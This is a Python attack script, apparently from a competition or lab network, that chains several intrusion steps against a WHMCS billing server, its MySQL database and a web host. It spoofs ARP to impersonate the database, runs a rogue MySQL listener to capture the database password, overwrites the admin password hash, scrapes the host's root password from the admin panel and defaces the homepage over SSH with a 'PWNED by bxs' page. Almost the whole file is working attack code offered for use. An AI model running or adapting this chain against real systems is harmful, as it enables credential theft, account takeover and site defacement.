#!/usr/bin/env python3
# ============================================================================
#  revenge exp — Windows attack-machine entry point
#
#  Run on the laptop that is plugged into the target switch and configured
#  with 192.168.100.128 (or DHCP in 192.168.100.0/24).
#
#      py run_all_win.py                 # auto-detect the 192.168.100.x adapter
#      py run_all_win.py --ip 192.168.100.128 --iface "Ethernet"
#      py run_all_win.py --no-ssh       # stop after printing the root password
#
#  Requires (already present on this laptop): Python 3, scapy + Npcap,
#  paramiko, cryptography.  UAC will be requested (netsh/firewall changes).
#  Files needed next to this script: rogue_win.py, exp_bxs.py, key.pem, pub.pem
# ============================================================================
import os, sys, time, socket, subprocess, threading, re, http.client, urllib.parse, ctypes, shutil

CLOUD = "192.168.100.100"
DB    = "192.168.100.101"
HOST  = "192.168.100.123"
ADMIN_USER = "admin"
ADMIN_PASS = "Pwned123!"
ADMIN_HASH = "$2y$10$RpzBPJB5ZDFP9xHOt7GmS.FIVKmVXRcUo9h0bf6T6yQvC8JmDHN3G"
PAGE = ("""<html>
<head><meta charset="utf-8"><title>PWNED by bxs</title></head>
<body style="background:#000;color:#0f0;font-family:monospace;text-align:center;padding-top:20vh">
<h1 style="font-size:64px">PWNED by bxs</h1>
<h2 style="font-size:40px">关注BXS喵，关注BXS谢谢喵</h2>
</body></html>
""").encode("utf-8")
HERE = os.path.dirname(os.path.abspath(__file__))
ROGUE = os.path.join(HERE, "rogue_win.py")
HARVEST = os.path.join(HERE, "harvest_win.txt")
ROGUE_PORT = 13306
IFACE_NAME = None
IFACE_MAC = None
SCAPY_IFACE = None

def mc(m):
    m = (m or "").replace("-", "").replace(":", "").lower()
    return ":".join(m[i:i+2] for i in range(0, 12, 2)) if len(m) == 12 else m

def log(*a): print("[*]", *a, flush=True)
def ok(*a):  print("[+]", *a, flush=True)
def err(*a): print("[-]", *a, flush=True)

def is_admin():
    try: return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception: return False

def elevate():
    if is_admin(): return False
    params = '"%s" %s' % (os.path.abspath(__file__), " ".join('"%s"' % a if " " in a else a for a in sys.argv[1:]))
    ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, params, None, 1)
    return True

def ps(cmd):
    full = "[Console]::OutputEncoding=[Text.Encoding]::UTF8; " + cmd
    r = subprocess.run(["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", full],
                       capture_output=True, text=True, encoding="utf-8", errors="replace")
    return (r.stdout or "").strip()

def netsh(*args):
    return subprocess.run(["netsh"] + list(args), capture_output=True, text=True, encoding="utf-8", errors="replace").stdout

def find_iface(ip):
    # prefer the adapter explicitly configured with the target IP; never pick a VMware virtual adapter if a real one exists
    q = "Get-NetIPAddress -AddressFamily IPv4 | Where-Object {$_.IPAddress -like '192.168.100.*'} | Select-Object -ExpandProperty InterfaceAlias"
    names = [x.strip() for x in ps(q).splitlines() if x.strip()]
    if ip in ("192.168.100.128",):
        q2 = "(Get-NetIPAddress -AddressFamily IPv4 -IPAddress '%s').InterfaceAlias" % ip
        n2 = ps(q2)
        if n2: names.insert(0, n2)
    real = [n for n in names if "vmware" not in n.lower()]
    name = real[0] if real else (names[0] if names else "")
    if not name: return None, None, None
    mac = ps("(Get-NetAdapter -Name '%s').MacAddress" % name).replace("-", "").replace(":", "").lower()
    return name, mac, mac

def scapy_iface_by_mac(mac):
    from scapy.all import conf
    for i in conf.ifaces.values():
        try:
            if str(getattr(i, "mac", "")).lower().replace(":", "") == mac:
                return i
        except Exception:
            pass
    return None

def arp_frame(iface, eth_src, op, hwsrc, psrc, hwdst, pdst, eth_dst="ff:ff:ff:ff:ff:ff"):
    from scapy.all import Ether, ARP
    return Ether(src=mc(eth_src), dst=mc(eth_dst)) / ARP(op=op, hwsrc=mc(hwsrc), psrc=psrc, hwdst=mc(hwdst), pdst=pdst)

def arp_mac(ip, timeout=2):
    # populate / read the Windows ARP table (most reliable on Windows/Npcap)
    try:
        subprocess.run(["ping", "-n", "1", "-w", "600", ip], capture_output=True)
        out = subprocess.run(["arp", "-a"], capture_output=True, text=True, encoding="utf-8", errors="replace").stdout
        m = re.search(r"%s\s+([0-9a-fA-F]{2}[-:][0-9a-fA-F]{2}[-:][0-9a-fA-F]{2}[-:][0-9a-fA-F]{2}[-:][0-9a-fA-F]{2}[-:][0-9a-fA-F]{2})" % re.escape(ip), out)
        if m:
            mac = m.group(1).replace("-", "").replace(":", "").lower()
            if mac != (IFACE_MAC or ""):
                return ":".join(mac[i:i+2] for i in range(0, 12, 2))
    except Exception:
        pass
    from scapy.all import srp, Ether, ARP
    try:
        ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip), timeout=timeout, iface=SCAPY_IFACE, verbose=False)
        for s, r in ans:
            return r.hwsrc
    except Exception:
        pass
    return None

def send_arp(iface, eth_src, op, hwsrc, psrc, pdst, n=5):
    from scapy.all import sendp
    f = arp_frame(iface, eth_src, op, hwsrc, psrc, "ff:ff:ff:ff:ff:ff", pdst)
    for _ in range(n):
        sendp(f, iface=SCAPY_IFACE, verbose=False)

class Flood(threading.Thread):
    def __init__(self, claim, target, mac):
        super().__init__(daemon=True)
        self.claim, self.target, self.mac = claim, target, mac
        self.stop_ev = threading.Event()
    def run(self):
        from scapy.all import sendp
        f = arp_frame(SCAPY_IFACE, mc(self.mac), 2, mc(self.mac), self.claim, "ff:ff:ff:ff:ff:ff", self.target)
        while not self.stop_ev.is_set():
            try: sendp(f, iface=SCAPY_IFACE, verbose=False)
            except Exception: pass
            time.sleep(0.05)
    def stop(self): self.stop_ev.set(); self.join(timeout=2)

def http_get(host, path, timeout=5):
    try:
        h = http.client.HTTPConnection(host, 80, timeout=timeout)
        h.request("GET", path, headers={"User-Agent": "Mozilla/5.0"})
        r = h.getresponse(); b = r.read(); h.close(); return r.status, b
    except Exception:
        return 0, b""

class HTTP:
    def __init__(self, host): self.host = host; self.cookies = {}
    def _cookie(self, r):
        for k, v in r.getheaders():
            if k.lower() == "set-cookie":
                nv = v.split(";", 1)[0]
                if "=" in nv:
                    n, val = nv.split("=", 1); self.cookies[n.strip()] = val.strip()
    def get(self, path, timeout=20):
        h = http.client.HTTPConnection(self.host, 80, timeout=timeout)
        h.request("GET", path, headers={"Cookie": "; ".join("%s=%s" % kv for kv in self.cookies.items()), "User-Agent": "Mozilla/5.0"})
        r = h.getresponse(); b = r.read(); self._cookie(r); out = (r.status, dict(r.getheaders()), b); h.close(); return out
    def post(self, path, data, timeout=60):
        h = http.client.HTTPConnection(self.host, 80, timeout=timeout)
        b = urllib.parse.urlencode(data)
        h.request("POST", path, body=b, headers={"Content-Type": "application/x-www-form-urlencoded", "Cookie": "; ".join("%s=%s" % kv for kv in self.cookies.items()), "User-Agent": "Mozilla/5.0"})
        r = h.getresponse(); bb = r.read(); self._cookie(r); out = (r.status, dict(r.getheaders()), bb); h.close(); return out

def wait_cloud(timeout=90):
    t0 = time.time()
    while time.time() - t0 < timeout:
        st, _ = http_get(CLOUD, "/", timeout=4)
        if st == 200: return True
        time.sleep(1)
    return False

def sql_update(pw):
    sys.path.insert(0, HERE)
    argv = sys.argv[:]
    sys.argv = ["x", "127.0.0.1", "3306"]
    import exp_bxs
    sys.argv = argv
    orig = exp_bxs.socket.create_connection
    def create(addr, timeout=15, *a, **k):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind((CLOUD, 0)); s.settimeout(timeout); s.connect(addr); return s
    exp_bxs.socket.create_connection = create
    try:
        c = exp_bxs.Conn(DB, 3306, "cloud", pw, timeout=30)
        log("db user:", c.query("SELECT CURRENT_USER()"))
        try: c.query("DELETE FROM cloud.tblbannedips")
        except Exception: pass
        c.query("UPDATE cloud.tbladmins SET password='%s', passwordhash='%s', loginattempts=0, disabled=0 WHERE id=1" % (ADMIN_HASH, ADMIN_HASH))
        row = c.query("SELECT id,username,password FROM cloud.tbladmins")
        c.close()
        ok("admin row:", row)
    finally:
        exp_bxs.socket.create_connection = orig

def admin_login():
    w = HTTP(CLOUD)
    st, hd, body = w.get("/admin/login.php")
    m = re.search(rb'name="token" value="([0-9a-f]+)"', body)
    if not m: err("login token not found"); return None
    st, hd, body = w.post("/admin/dologin.php", {"token": m.group(1).decode(), "username": ADMIN_USER,
                         "password": ADMIN_PASS, "rememberme": "1", "redirect": ""})
    loc = hd.get("Location", "")
    if st in (301, 302, 303) and "incorrect" not in loc:
        st2, hd2, b2 = w.get("/admin/index.php", timeout=30)
        if b"Dashboard" in b2:
            ok("admin login OK"); return w
    err("admin login failed (Location=%r)" % loc)
    return None

def service_password(w):
    st, hd, body = w.get("/admin/clientsservices.php?userid=1")
    m = re.search(rb'name="password" value="([^"]+)"', body)
    return m.group(1).decode() if m else None

def ssh_write(pw):
    import paramiko
    c = paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, 22, "root", pw, timeout=15, look_for_keys=False, allow_agent=False)
    stdin, stdout, stderr = c.exec_command("cat > /var/www/html/index.html; echo __OK__")
    stdin.write(PAGE); stdin.channel.shutdown_write()
    out = stdout.read().decode(errors="replace"); c.close()
    return "__OK__" in out

def harvest_count():
    try: return sum(1 for _ in open(HARVEST, "rb"))
    except Exception: return 0

def harvest_new(before):
    try:
        lines = open(HARVEST, "rb").read().decode(errors="replace").splitlines()
    except Exception:
        return None
    for ln in lines[before:]:
        m = re.search(r"password=(\S+)", ln)
        if m: return m.group(1)
    return None

def main():
    global IFACE_NAME, IFACE_MAC, SCAPY_IFACE
    args = sys.argv[1:]
    no_ssh = "--no-ssh" in args
    target_ip = "192.168.100.128"
    for i, a in enumerate(args):
        if a == "--ip" and i + 1 < len(args): target_ip = args[i+1]
        if a == "--iface" and i + 1 < len(args): IFACE_NAME = args[i+1]
    if elevate():
        print("elevated window started"); return 0
    if not is_admin():
        err("administrator privileges required"); return 1
    import scapy  # noqa
    if IFACE_NAME:
        IFACE_MAC = ps("(Get-NetAdapter -Name '%s').MacAddress" % IFACE_NAME).replace("-", "").replace(":", "").lower()
    else:
        IFACE_NAME, IFACE_MAC, _ = find_iface(target_ip)
    if not IFACE_NAME or not IFACE_MAC:
        err("no adapter with a 192.168.100.x address found; configure the IPv4 first or use --iface"); return 1
    SCAPY_IFACE = scapy_iface_by_mac(IFACE_MAC)
    if SCAPY_IFACE is None:
        err("scapy iface not found for %s" % IFACE_MAC); return 1
    log("adapter=%r mac=%s ip=%s" % (IFACE_NAME, mc(IFACE_MAC), ps("(Get-NetIPAddress -InterfaceAlias '%s' -AddressFamily IPv4 | Where-Object {$_.IPAddress -like '192.168.100.*'}).IPAddress" % IFACE_NAME)))

    # if the real (non-VMware) adapter is the target, drop conflicting 192.168.100.x aliases from VMware adapters
    if "vmware" not in IFACE_NAME.lower():
        q = "Get-NetIPAddress -AddressFamily IPv4 | Where-Object {$_.IPAddress -like '192.168.100.*' -and $_.InterfaceAlias -like '*VMware*'} | ForEach-Object { $_.InterfaceAlias + '|' + $_.IPAddress }"
        for line in ps(q).splitlines():
            if "|" in line:
                nm, ipv = line.split("|", 1)
                netsh("interface", "ip", "delete", "address", "name=%s" % nm.strip(), "addr=%s" % ipv.strip())
                log("removed conflicting %s from %s" % (ipv.strip(), nm.strip()))

    cloud_mac = arp_mac(CLOUD); db_mac = arp_mac(DB)
    log("cloud mac=%s db mac=%s" % (cloud_mac or "?", db_mac or "?"))
    if not cloud_mac or not db_mac:
        err("could not resolve target MACs (is the target network up?)"); return 1

    # ---- phase 1: steal the rotating DB password
    log("phase 1: claim %s, portproxy 3306 -> rogue %d, trigger http://%s/" % (DB, ROGUE_PORT, CLOUD))
    netsh("interface", "ipv4", "set", "interface", IFACE_NAME, "dadtransmits=0")
    netsh("interface", "ip", "delete", "address", "name=%s" % IFACE_NAME, "addr=%s" % CLOUD)
    netsh("interface", "ip", "delete", "address", "name=%s" % IFACE_NAME, "addr=%s" % DB)
    netsh("interface", "ip", "add", "address", "name=%s" % IFACE_NAME, "addr=%s" % DB, "mask=255.255.255.0")
    netsh("interface", "portproxy", "delete", "v4tov4", "listenaddress=127.0.0.1", "listenport=%d" % ROGUE_PORT)
    netsh("interface", "portproxy", "delete", "v4tov4", "listenaddress=%s" % DB, "listenport=3306")
    netsh("interface", "portproxy", "add", "v4tov4", "listenaddress=%s" % DB, "listenport=3306",
          "connectaddress=127.0.0.1", "connectport=%d" % ROGUE_PORT)
    subprocess.run(["netsh", "advfirewall", "firewall", "add", "rule", "name=revenge3306",
                    "dir=in", "action=allow", "protocol=TCP", "localport=3306"], capture_output=True)
    before = harvest_count()
    logf = open(os.path.join(HERE, "rogue_win.out"), "w")
    rogue = subprocess.Popen([sys.executable, ROGUE, "127.0.0.1", str(ROGUE_PORT)], stdout=logf, stderr=logf)
    time.sleep(1.5)
    flood = Flood(DB, CLOUD, IFACE_MAC); flood.start()
    pw = None
    for _ in range(20):
        http_get(CLOUD, "/", timeout=3)
        pw = harvest_new(before)
        if pw: break
        time.sleep(0.3)
    flood.stop()
    try: rogue.terminate()
    except Exception: pass
    netsh("interface", "portproxy", "delete", "v4tov4", "listenaddress=%s" % DB, "listenport=3306")
    netsh("interface", "ip", "delete", "address", "name=%s" % IFACE_NAME, "addr=%s" % DB)
    send_arp(IFACE_NAME, IFACE_MAC, 1, db_mac, DB, CLOUD, 5)       # restore cloud neighbor .101 (always)
    if not pw:
        err("failed to harvest DB password"); return 2
    ok("DB password = %s" % pw)
    wait_cloud()

    # ---- phase 2: source .100 -> real db, rewrite admin
    log("phase 2: claim %s toward %s, update tbladmins" % (CLOUD, DB))
    netsh("interface", "ip", "add", "address", "name=%s" % IFACE_NAME, "addr=%s" % CLOUD, "mask=255.255.255.0")
    flood = Flood(CLOUD, DB, IFACE_MAC); flood.start()
    time.sleep(0.5)
    try:
        sql_update(pw)
    finally:
        flood.stop()
    send_arp(IFACE_NAME, IFACE_MAC, 1, cloud_mac, CLOUD, DB, 5)    # restore db neighbor .100
    time.sleep(1)
    netsh("interface", "ip", "delete", "address", "name=%s" % IFACE_NAME, "addr=%s" % CLOUD)
    for _ in range(3): send_arp(IFACE_NAME, IFACE_MAC, 1, cloud_mac, CLOUD, DB, 3)
    for _ in range(3): send_arp(IFACE_NAME, IFACE_MAC, 1, db_mac, DB, CLOUD, 3)
    if not wait_cloud():
        err("cloud did not recover"); return 3
    log("cloud restored")

    # ---- phase 3+4
    log("phase 3: WHMCS admin login")
    w = admin_login()
    if not w: return 4
    rootpw = service_password(w)
    if not rootpw:
        err("service password not found"); return 5
    ok("host root password = %s" % rootpw)
    if no_ssh:
        err("--no-ssh: root password printed above"); return 0
    log("phase 4: ssh root@%s and write page" % HOST)
    if ssh_write(rootpw):
        time.sleep(0.5)
        st, body = http_get(HOST, "/", timeout=6)
        ok("homepage defaced:", st == 200 and b"PWNED by bxs" in body)
        return 0
    err("ssh failed; root password = %s" % rootpw); return 6

if __name__ == "__main__":
    rc = main()
    if getattr(sys, "frozen", False) or "--no-pause" not in sys.argv:
        try: input("\npress Enter to exit...")
        except Exception: pass
    sys.exit(rc)
